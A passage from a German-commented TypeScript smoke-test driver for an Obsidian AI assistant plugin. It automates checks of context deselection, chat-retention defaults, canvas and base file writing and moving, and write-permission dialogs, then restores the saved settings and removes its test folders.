            if (${tippen}) { i.value = ${JSON.stringify(frage)}; i.dispatchEvent(new Event("input", { bubbles: true })); }
            b.click(); return true;`);
          if (!geklickt) return false;
          const bis = Date.now() + 20_000;
          while (Date.now() < bis && stubAbwahl.bodies.length === davor) await new Promise((r) => setTimeout(r, 200));
          await pollUntil<boolean>(cdp, `return ${PL}.busy ? null : true;`, 20_000, 200);
          return stubAbwahl.bodies.slice(davor).some((body) => JSON.stringify([...body.messages].reverse().find((m) => m.role === "user")?.content ?? "").includes(frage));
        };
        /** „Bearbeiten“ unter der eigenen Frage, Rückfrage bestätigen; wahr, wenn die Frage wieder in der Eingabe steht. */
        const bearbeiten = async (frage: string): Promise<boolean> => {
          await tab("chat");
          const geklickt = await cdp.evaluate<boolean>(`const b = document.querySelector(".koda-root .koda-question-actions .koda-edit"); b?.click(); return !!b;`);
          if (!geklickt) return false;
          await pollUntil<boolean>(cdp, `
            const b = [...document.querySelectorAll(".modal-container button")].find((x) => ["Edit", "Bearbeiten"].includes(x.textContent.trim()));
            b?.click(); return b ? true : null;`, 8000, 200);
          return (await pollUntil<boolean>(cdp, `return document.querySelector(".koda-root textarea.koda-input")?.value === ${JSON.stringify(frage)} ? true : null;`, 8000, 200)) === true;
        };
        const andereOeffnen = (): Promise<boolean> => cdp.evaluate<boolean>(`
          const blaetter = []; app.workspace.iterateRootLeaves((l) => blaetter.push(l));
          let l = blaetter.find((x) => x.getViewState().state?.file === ${JSON.stringify(DANEBEN)});
          if (!l) { l = app.workspace.getLeaf("tab"); await l.openFile(app.vault.getFileByPath(${JSON.stringify(DANEBEN)})); }
          await app.workspace.revealLeaf(l); app.workspace.setActiveLeaf(l, { focus: true });
          await new Promise((r) => setTimeout(r, 800));
          return app.workspace.getActiveFile()?.path === ${JSON.stringify(DANEBEN)};`);
        const umbenennen = (): Promise<boolean> => cdp.evaluate<boolean>(`
          await app.fileManager.renameFile(app.vault.getFileByPath(${JSON.stringify(ABGEWAEHLT)}), ${JSON.stringify(UMBENANNT)});
          await new Promise((r) => setTimeout(r, 800));
          return app.workspace.getActiveFile()?.path === ${JSON.stringify(UMBENANNT)};`);

        type Fall = { punkt: (typeof PUNKTE)[number]; nr: number; modus: "note" | "tabs"; wechsel: () => Promise<boolean>; neuSenden: boolean };
        const faelle: Fall[] = [
          { punkt: P164, nr: 164, modus: "note", wechsel: umbenennen, neuSenden: true },
          { punkt: P165, nr: 165, modus: "tabs", wechsel: andereOeffnen, neuSenden: true },
          { punkt: P166, nr: 166, modus: "tabs", wechsel: andereOeffnen, neuSenden: false },
        ];
        try {
          for (const fall of faelle) {
            const marke = `W50-ABGEWAEHLT-${fall.nr}`;
            const daneben = `W50-DANEBEN-${fall.nr}`;
            try {
              await aufbau(fall.modus, marke, daneben);
              const wahl = await abwaehlen(marke);
              if (!wahl.vorherDrin || !wahl.ab) throw new Error(`Vorbedingung: vorher im Kontext ${wahl.vorherDrin}, Häkchen ${wahl.chips}, abgewählt ${wahl.ab}`);
              const start = stubAbwahl.bodies.length;
              const erste = `W50-Frage-${fall.nr}-eins`;
              const zweite = fall.neuSenden ? erste : `W50-Frage-${fall.nr}-zwei`;
              const ankam1 = await sende(erste, true);
              const gewechselt = await fall.wechsel();
              const geholt = fall.neuSenden ? await bearbeiten(erste) : true;
              const ankam2 = geholt && (await sende(zweite, !fall.neuSenden));
              if (!ankam1 || !gewechselt || !geholt) throw new Error(`Ablauf: erste Anfrage ${ankam1}, Wechsel ${gewechselt}, Frage zurück in der Eingabe ${geholt}`);
              const anfragen = stubAbwahl.bodies.slice(start).map((body) => JSON.stringify(body.messages));
              const mitText = anfragen.flatMap((text, i) => (text.includes(marke) ? [i + 1] : []));
              const nachbarDrin = fall.modus === "note" ? true : anfragen.at(-1)?.includes(daneben) === true;
              record(fall.punkt, ankam2 && mitText.length === 0 && nachbarDrin,
                `vorher im Kontext, ${wahl.chips} Häkchen abgewählt (Kontext danach ${wahl.danachDrin ? "MIT" : "ohne"} Text) · zweite Anfrage angekommen ${ankam2} · ${anfragen.length} Anfragen, mit dem abgewählten Text: ${mitText.length === 0 ? "keine" : `Nr. ${mitText.join(", ")}`}${fall.modus === "tabs" ? ` · Nachbar-Notiz in der letzten Anfrage ${nachbarDrin}` : ""}`);
            } catch (error) { unmeasured(fall.punkt, `Abbruch: ${errorMessage(error)}`); }
          }
        } finally {
          await schliesseDialog(cdp).catch(() => undefined);
          await cdp.evaluate(`
            const p = ${PL}; p.settings.endpoints = ${JSON.stringify(vorher.endpoints)}; p.settings.contextModeDefault = ${JSON.stringify(vorher.modus)};
            p.settings.contextKeepChoices = ${JSON.stringify(vorher.behalten)}; p.settings.contextSections = ${JSON.stringify(vorher.abschnitte)};
            await p.saveSettings(); await p.newChat(); p.resetContextSelection();
            const haupt = []; app.workspace.iterateRootLeaves((l) => haupt.push(l)); for (const l of haupt.slice(1)) l.detach();
            ${ordnerWeg}
            return true;`).catch(() => undefined);
          await tab("chat").catch(() => undefined);
          await stubAbwahl.close();
        }
      }

      // --- 167. Welle 50, Vergangene Chats ab Werk: data.json ohne `chatKeep` und mit gespeicherter 0, je nach einem Neuladen des Plugins. ---
      {
        const P167 = PUNKTE.find((n) => n.startsWith("167. "))!;
        const PL = `app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}]`;
        const ID = JSON.stringify(PLUGIN_ID);
        const datei = await cdp.evaluate<string>(`return ${PL}.manifest.dir + "/data.json";`);
        const sicherung = await cdp.evaluate<string>(`return await app.vault.adapter.read(${JSON.stringify(datei)});`);
        /** Plugin aus, data.json schreiben, Plugin an, Sidebar öffnen (der Befehl gilt nur bei offener Sidebar). */
        const neuGeladen = async (aendern: string): Promise<{ keep: number; befehl: boolean; inDatei: unknown }> => {
          await cdp.evaluate(`
            await app.plugins.disablePlugin(${ID});
            const d = JSON.parse(await app.vault.adapter.read(${JSON.stringify(datei)})); ${aendern}
            await app.vault.adapter.write(${JSON.stringify(datei)}, JSON.stringify(d, null, 2));
            await app.plugins.enablePlugin(${ID});
            await ${PL}.activateView();
            await new Promise((r) => setTimeout(r, 1000));
            return true;`);
          return cdp.evaluate(`
            const p = ${PL};
            const befehl = app.commands.commands[${ID} + ":open-past-chats"]?.checkCallback?.(true) === true;
            await p.saveSettings();
            return { keep: p.settings.chatKeep, befehl, inDatei: JSON.parse(await app.vault.adapter.read(${JSON.stringify(datei)})).chatKeep };`);
        };
        try {
          const ohne = await neuGeladen("delete d.chatKeep;");
          const null0 = await neuGeladen("d.chatKeep = 0;");
          record(P167, ohne.keep === 50 && ohne.befehl && ohne.inDatei === 50 && null0.keep === 0 && !null0.befehl && null0.inDatei === 0,
            `ohne gespeicherten Wert: ${ohne.keep} (soll 50), Befehl verfügbar ${ohne.befehl}, gespeichert ${String(ohne.inDatei)} · gespeicherte 0: ${null0.keep}, Befehl verfügbar ${null0.befehl} (soll nein), gespeichert ${String(null0.inDatei)}`);
        } catch (error) {
          unmeasured(P167, `Abbruch: ${errorMessage(error)}`);
        } finally {
          await cdp.evaluate(`
            await app.plugins.disablePlugin(${ID});
            await app.vault.adapter.write(${JSON.stringify(datei)}, ${JSON.stringify(sicherung)});
            await app.plugins.enablePlugin(${ID});
            await ${PL}.activateView();
            return true;`).catch(() => undefined);
        }
      }


      // --- 168–172. Koda schreibt .canvas und .base (Spec 2026-12-30) -----------------------------------------------------
      // Die Naht zum Host: öffnet Obsidian, was Koda angelegt hat; überlebt ein Ersetzen die offene Ansicht; zieht Obsidian
      // beim Verschieben die Verweise nach. Die Werkzeuge laufen über `buildTools().run`, die Freigabe über den echten Dialog.
      // Gegenprobe je Punkt an einem mutierten Build, Ergebnis in docs/SMOKE.md.
      {
        const [P168, P169, P170, P171, P172] = [168, 169, 170, 171, 172].map((i) => PUNKTE.find((n) => n.startsWith(`${i}. `))!) as [(typeof PUNKTE)[number], (typeof PUNKTE)[number], (typeof PUNKTE)[number], (typeof PUNKTE)[number], (typeof PUNKTE)[number]];
        const PL = `app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}]`;
        const ORDNER = "Smoke-Formate";
        const BOARD = `${ORDNER}/board.canvas`;
        const LISTE = `${ORDNER}/liste.base`;
        const ZIEL = `${ORDNER}/ziel.md`;
        const ZIEL_NEU = `${ORDNER}/Neu/ziel-neu.md`;
        const BOARD_NEU = `${ORDNER}/Neu/board.canvas`;
        const VERWEIS = `${ORDNER}/verweis.md`;
        const canvasText = (text: string): string => JSON.stringify({
          nodes: [
            { id: "a", type: "text", x: 0, y: 0, width: 260, height: 120, text },
            { id: "b", type: "file", x: 320, y: 0, width: 320, height: 240, file: ZIEL },
          ],
          edges: [{ id: "e1", fromNode: "a", toNode: "b" }],
        }, null, "\t");
        const baseText = (ansicht: string, ordner = "Notes"): string => `filters:\n  and:\n    - file.inFolder("${ordner}")\nviews:\n  - type: table\n    name: ${ansicht}\n`;
        type Lauf = { ok: boolean; content?: string; error?: string };
        /** Ruft ein Werkzeug; erscheint eine Freigabe, klickt der Treiber „Write“ (nie „für den Ordner erlauben“), „Apply all“ bzw. den Verschiebe-Knopf. */
        const werkzeug = async (name: string, args: unknown): Promise<{ r: Lauf | null; gefragt: boolean }> => {
          await cdp.evaluate(`window.__kodaFormat = null; ${PL}.buildTools().run(${JSON.stringify(name)}, ${JSON.stringify(args)}).then((r) => { window.__kodaFormat = r; }); return true;`);
          const erstes = await pollUntil<string>(cdp, `return window.__kodaFormat ? "fertig" : document.querySelector(".modal-container .modal-button-container button") ? "dialog" : null;`, 8000);
          if (erstes === "dialog") {
            // Ein Ersetzen öffnet „Änderungen prüfen“ (Hauptknopf „Alles übernehmen“), Anlegen und Verschieben den Freigabe-Dialog.
            await clickReal(cdp, `document.querySelector(".okit-change-review-modal .modal-button-container button.mod-cta")
              ?? [...document.querySelectorAll(".modal-container .modal-button-container button")].find((b) => /^(Write|Schreiben|Move|Verschieben|Rename|Umbenennen)$/.test(b.innerText.trim())) ?? null`);
          }
          const r = (await pollUntil<Lauf>(cdp, `return window.__kodaFormat;`, 8000)) ?? null;
          return { r, gefragt: erstes === "dialog" };
        };
        const lies = (pfad: string): Promise<string | null> => cdp.evaluate<string | null>(`const f = app.vault.getFileByPath(${JSON.stringify(pfad)}); return f ? await app.vault.read(f) : null;`);
        const oeffne = (pfad: string, marke: string): Promise<unknown> => cdp.evaluate(`
          const l = app.workspace.getLeaf("tab"); await l.openFile(app.vault.getFileByPath(${JSON.stringify(pfad)}));
          window.${marke} = l; app.workspace.revealLeaf(l); return true;`);
        const ansichtCanvas = `
          const v = window.__kodaBoard?.view;
          if (!v || !v.canvas) return null;
          const karten = [...v.canvas.nodes.values()];
          return { typ: v.getViewType(), karten: karten.length, gezeichnet: v.containerEl.querySelectorAll(".canvas-node").length, text: v.containerEl.innerText };`;
        type Brett = { typ: string; karten: number; gezeichnet: number; text: string };
        const ansichtBase = `const v = window.__kodaListe?.view; return v ? { typ: v.getViewType(), text: v.containerEl.innerText } : null;`;
        const aufraeumenFormate = async (): Promise<void> => {
          await cdp.evaluate(`
            window.__kodaBoard?.detach(); window.__kodaListe?.detach(); window.__kodaBoard = window.__kodaListe = null;
            const o = app.vault.getAbstractFileByPath(${JSON.stringify(ORDNER)});
            if (o) await app.fileManager.trashFile(o);
            return true;`);
        };
        try {
          await aufraeumenFormate();
          await cdp.evaluate(`await app.vault.createFolder(${JSON.stringify(ORDNER)}); await app.vault.create(${JSON.stringify(ZIEL)}, "Zielnotiz der Datei-Karte\\n"); return true;`);

          // 168
          const neuBrett = await werkzeug("write_note", { path: BOARD, content: canvasText("Karte Eins"), mode: "create" });
          await oeffne(BOARD, "__kodaBoard").catch(() => undefined);
          const brett = await pollUntil<Brett>(cdp, `const b = await (async () => { ${ansichtCanvas} })(); return b && b.gezeichnet >= 2 && b.text.includes("Karte Eins") ? b : null;`, 10000)
            ?? await cdp.evaluate<Brett | null>(ansichtCanvas);
          record(P168, neuBrett.r?.ok === true && brett?.typ === "canvas" && brett.karten === 2 && brett.text.includes("Karte Eins"),
            `Werkzeug: ${neuBrett.r?.ok === true ? "ok" : `FEHLER (${neuBrett.r?.error ?? "kein Ergebnis"})`} · gefragt: ${neuBrett.gefragt} · Ansicht: ${brett?.typ ?? "keine"} · Karten im Modell: ${brett?.karten ?? 0}, gezeichnet: ${brett?.gezeichnet ?? 0} · Kartentext sichtbar: ${brett?.text.includes("Karte Eins") === true}`);

          // 169
          const neuListe = await werkzeug("write_note", { path: LISTE, content: baseText("Smoke169"), mode: "create" });
          await oeffne(LISTE, "__kodaListe").catch(() => undefined);
          type Tafel = { typ: string; text: string };
          const tafel = await pollUntil<Tafel>(cdp, `const b = await (async () => { ${ansichtBase} })(); return b && b.text.includes("Compaction") ? b : null;`, 10000)
            ?? await cdp.evaluate<Tafel | null>(ansichtBase);
          record(P169, neuListe.r?.ok === true && tafel?.typ === "bases" && tafel.text.includes("Compaction") && tafel.text.includes("Tools"),
            `Werkzeug: ${neuListe.r?.ok === true ? "ok" : `FEHLER (${neuListe.r?.error ?? "kein Ergebnis"})`} · gefragt: ${neuListe.gefragt} · Ansicht: ${tafel?.typ ?? "keine"} · Text der Ansicht: „${(tafel?.text ?? "").replace(/\s+/g, " ").slice(0, 160)}“`);

          // 170
          const kaputtesBrett = await werkzeug("write_note", { path: `${ORDNER}/kaputt.canvas`, content: '{"nodes":[\n {"id":"a",,}\n]}', mode: "create" });
          const kaputteListe = await werkzeug("write_note", { path: `${ORDNER}/kaputt.base`, content: 'views:\n  - type: table\n   name: schief\n', mode: "create" });
          const angelegt = await cdp.evaluate<string[]>(`return [${JSON.stringify(`${ORDNER}/kaputt.canvas`)}, ${JSON.stringify(`${ORDNER}/kaputt.base`)}].filter((p) => app.vault.getAbstractFileByPath(p));`);
          const meldungen = [kaputtesBrett, kaputteListe].map((l) => l.r?.error ?? "");
          record(P170, kaputtesBrett.r?.ok === false && kaputteListe.r?.ok === false && meldungen.every((m) => /Zeile \d+/.test(m)) && angelegt.length === 0 && !kaputtesBrett.gefragt && !kaputteListe.gefragt,
            `angelegt: ${angelegt.join(", ") || "nichts"} · gefragt: ${kaputtesBrett.gefragt || kaputteListe.gefragt} · Canvas: „${meldungen[0]}“ · Base: „${meldungen[1]!.replace(/\s+/g, " ")}“`);

          // 171 — die Base behält den Ansichtsnamen und wechselt den Filter: eine umbenannte Ansicht meldet Obsidian als
          // „View … not found“, weil die offene Ansicht den gewählten Namen festhält (gemessen 2026-12-30), auch nach dem Neuladen.
          const ersetztBrett = await werkzeug("write_note", { path: BOARD, content: canvasText("Karte Ersetzt"), mode: "replace" });
          const ersetztListe = await werkzeug("write_note", { path: LISTE, content: baseText("Smoke169", "Garden"), mode: "replace" });
          await new Promise((r) => setTimeout(r, 5000));
          const [plattBrett, plattListe] = [await lies(BOARD), await lies(LISTE)];
          const brettNach = await cdp.evaluate<Brett | null>(ansichtCanvas);
          await cdp.evaluate(`app.workspace.revealLeaf(window.__kodaListe); return true;`);
          await new Promise((r) => setTimeout(r, 500));
          const tafelNach = await cdp.evaluate<Tafel | null>(ansichtBase);
          await cdp.evaluate(`app.workspace.revealLeaf(window.__kodaBoard); return true;`);
          await new Promise((r) => setTimeout(r, 500));
          const brettSicht = await cdp.evaluate<Brett | null>(ansichtCanvas);
          const platteListe = plattListe?.includes('inFolder("Garden")') === true;
          const tafelNeu = tafelNach?.text.includes("Tomatoes") === true && !tafelNach.text.includes("Compaction");
          const inAnsicht = brettSicht?.text.includes("Karte Ersetzt") === true && tafelNeu;
          record(P171, ersetztBrett.r?.ok === true && ersetztListe.r?.ok === true && plattBrett?.includes("Karte Ersetzt") === true && platteListe && inAnsicht,
            `Werkzeug: ${ersetztBrett.r?.ok === true ? "ok" : `Canvas FEHLER (${ersetztBrett.r?.error ?? "?"})`}/${ersetztListe.r?.ok === true ? "ok" : `Base FEHLER (${ersetztListe.r?.error ?? "?"})`} · Platte neu: Canvas ${plattBrett?.includes("Karte Ersetzt") === true}, Base ${platteListe} · Ansicht neu: Canvas ${brettSicht?.text.includes("Karte Ersetzt") === true} (Karten ${brettNach?.karten ?? 0}), Base ${tafelNeu} („${(tafelNach?.text ?? "").replace(/\s+/g, " ").slice(0, 120)}“)`);

          // 172
          await cdp.evaluate(`await app.vault.create(${JSON.stringify(VERWEIS)}, ${JSON.stringify(`kurz: [[board.canvas]]\nmit Pfad: [[${BOARD}]]\n`)}); return true;`);
          await pollUntil<boolean>(cdp, `return (app.metadataCache.resolvedLinks[${JSON.stringify(VERWEIS)}]?.[${JSON.stringify(BOARD)}] ?? 0) === 2;`, 8000);
          const zogZiel = await werkzeug("move_note", { source_path: ZIEL, destination_path: ZIEL_NEU });
          const karte = await pollUntil<boolean>(cdp, `const f = app.vault.getFileByPath(${JSON.stringify(BOARD)}); return f ? JSON.parse(await app.vault.read(f)).nodes.some((n) => n.file === ${JSON.stringify(ZIEL_NEU)}) : false;`, 8000);
          const zogBrett = await werkzeug("move_note", { source_path: BOARD, destination_path: BOARD_NEU });
          const link = await pollUntil<boolean>(cdp, `
            const t = await app.vault.read(app.vault.getFileByPath(${JSON.stringify(VERWEIS)}));
            const kurz = app.metadataCache.getFirstLinkpathDest("board.canvas", ${JSON.stringify(VERWEIS)});
            return kurz?.path === ${JSON.stringify(BOARD_NEU)} && !t.includes(${JSON.stringify(`[[${BOARD}]]`)});`, 8000);
          const [verweisText, brettText] = [await lies(VERWEIS), await lies(BOARD_NEU)];
          record(P172, zogZiel.r?.ok === true && zogBrett.r?.ok === true && karte === true && link === true,
            `Ziel verschoben: ${zogZiel.r?.ok === true ? "ok" : `FEHLER (${zogZiel.r?.error ?? "?"})`} · Datei-Karte zeigt auf den neuen Pfad: ${karte === true} · Canvas verschoben: ${zogBrett.r?.ok === true ? "ok" : `FEHLER (${zogBrett.r?.error ?? "?"})`} · Wikilinks folgen: ${link === true} („${(verweisText ?? "").replace(/\n/g, " | ")}“) · Canvas am neuen Ort: ${brettText !== null}`);
        } catch (error) {
          for (const p of [P168, P169, P170, P171, P172]) unmeasured(p, `Abbruch: ${errorMessage(error)}`);
        } finally {
          await schliesseDialog(cdp).catch(() => undefined);
          await aufraeumenFormate().catch(() => undefined);
        }
      }

      // --- 173–176. Schreibfreigaben (Spec 2026-12-30, Teil 2) -------------------------------------------------------------
      {
        const PL = `app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}]`;
        const [P173, P174, P175, P176] = [173, 174, 175, 176].map((i) => PUNKTE.find((n) => n.startsWith(`${i}. `))!) as [(typeof PUNKTE)[number], (typeof PUNKTE)[number], (typeof PUNKTE)[number], (typeof PUNKTE)[number]];
        const ORDNER = ["Smoke-Frei", "Smoke-Daneben"];
        const weg = `for (const f of ${JSON.stringify(ORDNER)}) { const a = app.vault.getAbstractFileByPath(f); if (a) await app.vault.delete(a, true); }`;
        type Lauf = { ok: boolean; content?: string; error?: string };
        const DIALOG = `return window.__kodaFrei ? "fertig" : document.querySelector(".modal-container .modal-button-container button") ? "dialog" : null;`;
        /** Ruft ein Werkzeug und wartet, bis es fertig ist oder ein Fenster offen steht; bei Fenster klickt der Treiber den genannten Knopf. */
        const ruf = async (name: string, args: unknown, knopf: RegExp): Promise<{ r: Lauf | null; gefragt: boolean }> => {
          await cdp.evaluate(`window.__kodaFrei = null; ${PL}.buildTools().run(${JSON.stringify(name)}, ${JSON.stringify(args)}).then((r) => { window.__kodaFrei = r; }); return true;`);
          const erstes = await pollUntil<string>(cdp, DIALOG, 8000);
          if (erstes === "dialog") await clickReal(cdp, `[...document.querySelectorAll(".modal-container .modal-button-container button")].find((b) => ${String(knopf)}.test(b.innerText.trim())) ?? null`);
          return { r: (await pollUntil<Lauf>(cdp, `return window.__kodaFrei;`, 8000)) ?? null, gefragt: erstes === "dialog" };
        };
        const NEIN = /^(Cancel|Abbrechen)$/;
        const tabNamen = (): Promise<string[]> => cdp.evaluate<string[]>(`
          const p = ${PL}; if (p.views().length === 0) await p.activateView();
          app.commands.executeCommandById(${JSON.stringify(`${PLUGIN_ID}:tab-abilities`)});
          await new Promise((r) => setTimeout(r, 800));
          return [...document.querySelectorAll(".koda-ab-body .koda-ab-grant .koda-ab-name")].map((n) => n.textContent);`);
        const gespeichert = await cdp.evaluate<{ v: boolean; f: string[] }>(`const s = ${PL}.settings; return { v: s.writeGrantVault, f: s.writeGrantFolders };`);
        try {
          await cdp.evaluate(`${weg} for (const f of ${JSON.stringify(ORDNER)}) await app.vault.createFolder(f); const p = ${PL}; p.settings.writeGrantVault = false; p.settings.writeGrantFolders = []; await p.saveSettings(); await p.newChat(); return true;`);

          // 173
          await cdp.evaluate(`window.__kodaFrei = null; ${PL}.buildTools().run("write_note", { path: "Smoke-Frei/eins.md", content: "eins", mode: "create" }).then((r) => { window.__kodaFrei = r; }); return true;`);
          const offen = (await pollUntil<string>(cdp, DIALOG, 8000)) === "dialog";
          const fenster = await cdp.evaluate<{ knoepfe: string[]; innen: boolean }>(`
            const m = [...document.querySelectorAll(".modal-container .modal")].pop(); const rahmen = m.getBoundingClientRect();
            const b = [...m.querySelectorAll(".modal-button-container button")];
            return { knoepfe: b.map((x) => x.innerText.trim()), innen: b.every((x) => { const r = x.getBoundingClientRect(); return r.width > 0 && r.left >= rahmen.left - 1 && r.right <= rahmen.right + 1 && r.bottom <= rahmen.bottom + 1; }) };`);
          await clickReal(cdp, `[...document.querySelectorAll(".modal-container .modal-button-container button")].find((b) => /Ganzen Vault|Whole vault/.test(b.innerText)) ?? null`);
          const erste = await pollUntil<Lauf>(cdp, `return window.__kodaFrei;`, 8000);
          const anlegen = await ruf("write_note", { path: "Smoke-Daneben/zwei.md", content: "zwei", mode: "create" }, NEIN);
          const ersetzen = await ruf("write_note", { path: "Smoke-Daneben/zwei.md", content: "ersetzt", mode: "replace" }, NEIN);
          const schieben = await ruf("move_note", { source_path: "Smoke-Daneben/zwei.md", destination_path: "Smoke-Frei/zwei.md" }, NEIN);
          const imTab = await tabNamen();
          record(P173, offen && fenster.knoepfe.length === 4 && fenster.innen && erste?.ok === true && [anlegen, ersetzen, schieben].every((x) => x.r?.ok === true && !x.gefragt) && imTab.some((n) => /Ganzer Vault|Whole vault/.test(n)),
            `Knöpfe: ${fenster.knoepfe.join(" | ")} (innerhalb ${fenster.innen}) · erstes Anlegen ${erste?.ok} · Anlegen/Ersetzen/Verschieben gefragt: ${[anlegen, ersetzen, schieben].map((x) => x.gefragt).join()} ok: ${[anlegen, ersetzen, schieben].map((x) => x.r?.ok ?? x.r?.error).join()} · Tab: ${imTab.join(", ")}`);

          // 174
          const loeschen = await ruf("delete_note", { path: "Smoke-Frei/eins.md" }, NEIN);
          const bleibt = await cdp.evaluate<boolean>(`return !!app.vault.getAbstractFileByPath("Smoke-Frei/eins.md");`);
          record(P174, loeschen.gefragt && loeschen.r?.ok === false && bleibt, `gefragt: ${loeschen.gefragt} · Ergebnis ok: ${loeschen.r?.ok} · Datei da: ${bleibt}`);

          // 175
          await cdp.evaluate(`await ${PL}.newChat(); return true;`);
          const neu = await ruf("write_note", { path: "Smoke-Frei/drei.md", content: "drei", mode: "create" }, NEIN);
          const tabLeer = await tabNamen();
          record(P175, neu.gefragt && neu.r?.ok === false && tabLeer.length === 0, `nach neuem Gespräch gefragt: ${neu.gefragt} · Tab-Zeilen: ${tabLeer.length}`);

          // 176
          await cdp.evaluate(`const p = ${PL}; p.settings.writeGrantFolders = ["Smoke-Frei"]; await p.saveSettings(); await app.plugins.disablePlugin(${JSON.stringify(PLUGIN_ID)}); await app.plugins.enablePlugin(${JSON.stringify(PLUGIN_ID)}); return true;`);
          await pollUntil<boolean>(cdp, `return ${PL}?.settings ? true : null;`, 10_000);
          const nachLaden = await cdp.evaluate<string[]>(`return ${PL}.settings.writeGrantFolders;`);
          await ruf("read_note", { path: "Smoke-Frei/eins.md" }, NEIN);
          const drin = await ruf("write_note", { path: "Smoke-Frei/eins.md", content: "neu", mode: "replace" }, NEIN);
          const daneben = await ruf("write_note", { path: "Smoke-Daneben/vier.md", content: "vier", mode: "create" }, NEIN);
          const tabDauer = await tabNamen();
          record(P176, nachLaden.join() === "Smoke-Frei" && drin.r?.ok === true && !drin.gefragt && daneben.gefragt && tabDauer.includes("Smoke-Frei"),
            `nach dem Neuladen: ${nachLaden.join()} · im Ordner gefragt: ${drin.gefragt} (ok ${drin.r?.ok ?? drin.r?.error}) · daneben gefragt: ${daneben.gefragt} · Tab: ${tabDauer.join(", ")}`);
        } catch (error) {
          for (const n of [P173, P174, P175, P176]) if (!bilanz.eintraege().some((x) => x.name === n)) unmeasured(n, `Abbruch: ${errorMessage(error)}`);
        } finally {
          await schliesseDialog(cdp).catch(() => undefined);
          await cdp.evaluate(`const p = ${PL}; p.settings.writeGrantVault = ${JSON.stringify(gespeichert.v)}; p.settings.writeGrantFolders = ${JSON.stringify(gespeichert.f)}; await p.saveSettings(); await p.newChat(); ${weg} app.commands.executeCommandById(${JSON.stringify(`${PLUGIN_ID}:tab-chat`)}); return true;`).catch(() => undefined);
        }
      }

  } finally {
    // Aufräumen darf nie am Ergebnis hängen: auch ein abgebrochener Lauf gibt die
    // EINSTELLUNGEN so zurück, wie er sie vorgefunden hat — sonst bleiben tote Endpunkte
    // beim Maintainer stehen.
    //
    // Was hier NICHT wiederhergestellt wird, und das ist Absicht: das laufende Gespräch.
    // Punkt 5 braucht ein frisches (`newChat()` vor dem Failover-Versuch), und der Aufruf
    // hier räumt dessen Fehlermeldung wieder weg. Der vorherige Verlauf ist damit aus der
    // Sidebar verschwunden: `newChat()` leert `current.jsonl`, ohne das Gespräch unter den
    // vergangenen Chats abzulegen. Gemessen am 2026-08-24: ein Smoke zwischen
    // zwei Messungen kostete den Verlauf, an dem gerade gemessen wurde.
    // Ein echtes Zurückschreiben wäre mehr Mechanik, als der Fall wert ist — die Warnung
    // im Kopfkommentar ist der billigere Weg.
    await zustand?.schliesse();
    await fake?.close();
    // Nach Ctrl-C druckt das Modul die Bilanz und beendet den Prozess selbst.
    if (istAbgebrochen()) return;
    cdp.close();
    // Auch nach einem Abbruch: nie aufgezeichnete Punkte zaehlen als „nichts gemessen“.
    abschluss();
    for (const w of herkunftsWarnungen) console.log(`\n${w}`);
  }
}

runDriver(main);
